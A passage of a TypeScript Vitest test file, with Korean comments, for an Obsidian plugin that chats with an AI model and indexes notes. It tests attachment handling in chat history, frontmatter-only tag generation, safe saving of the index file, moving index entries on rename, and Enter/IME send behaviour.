      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(), updateContextRing: vi.fn(),
      appendCitationWarning: vi.fn(), persistHistory: vi.fn(),
    });
    view.attachedFiles.set("note.md", "첨부한 본문");

    await view.handleSend();
    view.messages.push({ role: "user", content: "다음 질문", timestamp: Date.now() });
    const sent = view.buildConverseMessages();

    expect(view.messages[0].attachments).toEqual(["note.md"]);
    // 글 없이 도구만 쓰고 끝난 답도 기록에 남는다.
    expect(view.messages[1]).toMatchObject({ role: "assistant", content: "", toolCalls: [{ name: "read_note", input: "note.md" }] });
    expect(sent[1].content[0].text).toContain("read_note(note.md)");
    // 지난 질문에는 경로만 가고, 첨부 내용은 지금 질문에만 한 번 간다.
    expect(sent[0].content[0].text).toContain("note.md");
    expect(sent[0].content[0].text).not.toContain("첨부한 본문");
    expect(sent[2].content[0].text).toContain("첨부한 본문");
  });

  it("태그 생성은 본문을 바꾸지 않고 frontmatter 의 tags 에만 더한다", async () => {
    // 예전에는 본문의 #이전·#태그 같은 토큰을 지우고(코드의 #include 도 지워졌다) 파일 전체를 덮어썼다.
    const { plugin, app, MarkdownView } = runtime();
    await plugin.onload();
    const file = app.vault.getMarkdownFiles()[0];
    const original = "---\ntags: [이전]\naliases: [보존]\n---\n# 제목\n본문 #이전 #태그\n```c\n#include <stdio.h>\n```";
    await app.vault.modify(file, original);
    app.vault.modify.mockClear();
    const frontmatter: Record<string, unknown> = { tags: ["이전"], aliases: ["보존"] };
    Object.assign(app.metadataCache, { getFileCache: () => ({ frontmatter: { ...frontmatter } }) });
    const processFrontMatter = vi.fn(async (_file: unknown, fn: (fm: Record<string, unknown>) => void) => fn(frontmatter));
    Object.assign(app, { fileManager: { processFrontMatter } });
    app.workspace.getLeavesOfType.mockReturnValue([{ view: Object.assign(new MarkdownView(), { file }) }] as any);
    plugin.aiClient.converse = vi.fn().mockResolvedValue({
      contentBlocks: [{ type: "text", text: "새태그, 이전, 테스트" }],
    });

    const view = plugin.registerView.mock.calls[0][1]({});
    await view.generateTags();

    // 모델은 frontmatter 를 뺀 본문을 기존 태그까지 그대로 받는다.
    expect(plugin.aiClient.converse.mock.calls[0][0][0].content[0].text).toContain("본문 #이전 #태그");
    expect(app.vault.modify).not.toHaveBeenCalled();
    expect(await app.vault.read()).toBe(original);
    expect(frontmatter).toEqual({ tags: ["이전", "새태그", "테스트"], aliases: ["보존"] });
  });

  describe("색인 파일 저장", () => {
    const INDEX = ".agent-llms-index.json";
    const indexWrites = (app: ReturnType<typeof runtime>["app"]) =>
      app.vault.adapter.write.mock.calls.map(([path]: any[]) => path).filter((path: string) => path.startsWith(INDEX));

    it("색인 파일을 읽지 못하면 덮어쓰지 않고, 볼트 인덱싱을 다시 하면 새로 저장한다", async () => {
      // 예전에는 읽기 실패를 무시하고 빈 색인으로 시작해, 종료할 때 그 빈 색인으로 파일을 덮어썼다.
      const { plugin, app } = runtime();
      await plugin.onload();
      app.vault.adapter.exists.mockResolvedValue(true);
      app.vault.adapter.read.mockResolvedValue("{\"entries\": [");
      vi.spyOn(console, "error").mockImplementation(() => {});
      await plugin.loadIndex();

      await plugin.saveIndex();
      expect(indexWrites(app)).toEqual([]);

      plugin.indexer.client.getEmbedding = vi.fn(async () => [0.1, 0.2, 0.3]);
      await plugin.runVaultIndex();
      expect(indexWrites(app)).toEqual([`${INDEX}.bak`, INDEX]);
      vi.restoreAllMocks();
    });

    it("바뀐 색인만, 앱을 떠날 때와 종료하기 전에 저장한다", async () => {
      const { plugin, app, doc } = runtime();
      await plugin.onload();
      await plugin.loadIndex();
      const onVisibility = plugin.registerDomEvent.mock.calls.find(([, type]: any[]) => type === "visibilitychange")[2];
      const onQuit = app.workspace.on.mock.calls.find(([name]: any[]) => name === "quit")[1];
      const quitTasks: Promise<unknown>[] = [];
      const tasks = { add: (start: () => Promise<unknown>) => quitTasks.push(start()) };

      // 바뀐 것이 없으면 수십 MB 파일을 다시 쓰지 않는다.
      doc.visibilityState = "hidden";
      onVisibility();
      onQuit(tasks);
      await Promise.all(quitTasks);
      expect(indexWrites(app)).toEqual([]);

      plugin.indexer.client.getEmbedding = vi.fn(async () => [0.1, 0.2, 0.3]);
      await plugin.indexer.indexFile(app.vault.getMarkdownFiles()[0]);
      onVisibility();
      await plugin.saveIndex();
      expect(indexWrites(app)).toEqual([`${INDEX}.bak`, INDEX]);

      await plugin.indexer.indexFile(Object.assign(app.vault.getMarkdownFiles()[0], { stat: { mtime: 1 } }));
      onQuit(tasks);
      await Promise.all(quitTasks);
      expect(indexWrites(app)).toEqual([`${INDEX}.bak`, INDEX, `${INDEX}.bak`, INDEX]);
    });
  });

  it("노트 이름을 바꾸면 색인 항목을 새 경로로 옮겨 벡터를 다시 쓴다", async () => {
    const { plugin, app } = runtime();
    await plugin.onload();
    // 색인 파일을 읽은 뒤에야 볼트 변경을 색인에 반영한다.
    await plugin.startAfterLayoutReady();
    const file = app.vault.getMarkdownFiles()[0];
    plugin.indexer.client.getEmbedding = vi.fn(async () => [0.1, 0.2, 0.3]);
    await plugin.indexer.indexFile(file);
    const onRename = app.vault.on.mock.calls.find(([name]: any[]) => name === "rename")[1];

    onRename(Object.assign(file, { path: "moved.md", basename: "moved" }), "note.md");

    // 예전에는 구 경로 항목을 지우고 새로 색인해, 내용이 같아도 모든 조각을 다시 임베딩했다.
    const entries = plugin.indexer.getEntries();
    expect(entries.map((e: any) => [e.path, e.needsReindex, e.chunks[0].embedding.length])).toEqual([["moved.md", true, 3]]);
  });

  it.each([true, false])("모바일=%s: Enter와 IME 조합 중 전송 동작을 구분한다", async (mobile) => {
    const { plugin } = runtime(mobile);
    await plugin.onload();
    plugin.settings.autoAttachActiveNote = false;
    const view = plugin.registerView.mock.calls[0][1]({});
    Object.assign(view, {
      viewContainerEl: element(), containerEl: element(),
      uiEvents: { registerDomEvent: vi.fn(), registerEvent: vi.fn() },
      applyFontSize: vi.fn(), handleSend: vi.fn(),
    });
    await view.buildInputArea();
    const handler = view.uiEvents.registerDomEvent.mock.calls.find(
      ([target, event]: any[]) => target === view.inputEl && event === "keydown"
    )[2];
    const event = { key: "Enter", shiftKey: false, ctrlKey: false, metaKey: false, isComposing: false, preventDefault: vi.fn(), stopPropagation: vi.fn() };
    handler(event);
    expect(view.handleSend).toHaveBeenCalledTimes(mobile ? 0 : 1);
    expect(event.preventDefault).toHaveBeenCalledTimes(mobile ? 0 : 1);
    view.handleSend.mockClear();
    handler({ ...event, ctrlKey: true });
    expect(view.handleSend).toHaveBeenCalledTimes(1);
    handler({ ...event, isComposing: true });
    handler({ ...event, keyCode: 229 });
    expect(view.handleSend).toHaveBeenCalledTimes(1);
  });
});
